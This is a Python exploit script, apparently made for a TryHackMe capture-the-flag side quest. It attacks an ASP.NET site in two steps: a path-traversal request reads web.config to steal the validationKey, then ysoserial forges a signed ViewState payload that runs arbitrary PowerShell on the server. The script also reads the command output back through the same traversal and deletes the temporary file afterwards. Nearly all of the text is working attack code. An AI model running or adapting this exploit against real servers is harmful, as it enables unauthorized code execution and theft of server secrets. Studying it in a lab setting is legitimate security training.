#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Execute um trecho PowerShell no stream-web autorizado da SQ10.

Requer SQ10_STREAM_WEB e SQ10_YSOSERIAL no ambiente. Não guarda as chaves
do web.config: lê a configuração da instância em cada execução.
"""

import base64
import hashlib
import hmac
import os
import re
import struct
import subprocess
import sys
import time
import uuid

import requests


BASE = os.environ["SQ10_STREAM_WEB"].rstrip("/")
YSO = os.environ["SQ10_YSOSERIAL"]


def extract(pattern, text):
    match = re.search(pattern, text)
    if not match:
        raise RuntimeError(f"Missing pattern: {pattern}")
    return match.group(1)


def signed_payload(command, key, generator):
    generated = subprocess.run(
        ["mono", YSO, "-g", "TypeConfuseDelegate", "-f", "LosFormatter",
         "-c", command, "--minify", "--usesimpletype", "-o", "base64"],
        capture_output=True, text=True, timeout=60,
    )
    if generated.returncode:
        raise RuntimeError(generated.stderr[:1000])
    unsigned = base64.b64decode(generated.stdout.strip())
    modifier = struct.pack("<I", int(generator, 16))
    mac = hmac.new(key, unsigned + modifier, hashlib.sha1).digest()
    return base64.b64encode(unsigned + mac).decode()


def main(script):
    session = requests.Session()
    session.trust_env = False
    config = session.get(BASE + "/Download.aspx", params={"file": "../web.config"}, timeout=12)
    config.raise_for_status()
    key = bytes.fromhex(extract(r'validationKey="([0-9A-F]+)"', config.text))
    page = session.get(BASE + "/Default.aspx", timeout=12)
    page.raise_for_status()
    generator = extract(r'id="__VIEWSTATEGENERATOR" value="([0-9A-F]+)"', page.text)
    event_validation = extract(r'id="__EVENTVALIDATION" value="([^"]+)"', page.text)

    output_path = rf"C:\Windows\Temp\sq10_{uuid.uuid4().hex[:12]}.txt"
    wrapper = (
        "$ErrorActionPreference='Stop';"
        "try {"
        f"$sq10result = & {{ {script} }} 2>&1 | Out-String;"
        f"[IO.File]::WriteAllText('{output_path}', $sq10result)"
        "} catch {"
        f"[IO.File]::WriteAllText('{output_path}', ($_ | Out-String))"
        "}"
    )
    encoded = base64.b64encode(wrapper.encode("utf-16le")).decode()
    command = f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {encoded}"
    payload = signed_payload(command, key, generator)
    response = session.post(BASE + "/Default.aspx", data={
        "__VIEWSTATE": payload,
        "__VIEWSTATEGENERATOR": generator,
        "__EVENTVALIDATION": event_validation,
    }, timeout=30)
    output = None
    for attempt in range(30):
        time.sleep(0.75)
        output = session.get(BASE + "/Download.aspx", params={"file": output_path}, timeout=12)
        if output.status_code == 200:
            break
    print(f"POST={response.status_code} OUTPUT={output.status_code}")
    print(output.text[:12000])
    if output.status_code == 200:
        cleanup = f"Remove-Item -LiteralPath '{output_path}' -Force -ErrorAction SilentlyContinue"
        encoded_cleanup = base64.b64encode(cleanup.encode("utf-16le")).decode()
        cleanup_command = f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {encoded_cleanup}"
        try:
            session.post(BASE + "/Default.aspx", data={
                "__VIEWSTATE": signed_payload(cleanup_command, key, generator),
                "__VIEWSTATEGENERATOR": generator,
                "__EVENTVALIDATION": event_validation,
            }, timeout=30)
        except requests.RequestException:
            print("Aviso: não foi possível confirmar a limpeza da saída temporária", file=sys.stderr)
    return 0 if output.status_code == 200 else 1


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: sq10_viewstate_exec.py 'PowerShell snippet'", file=sys.stderr)
        sys.exit(2)
    sys.exit(main(" ".join(sys.argv[1:])))
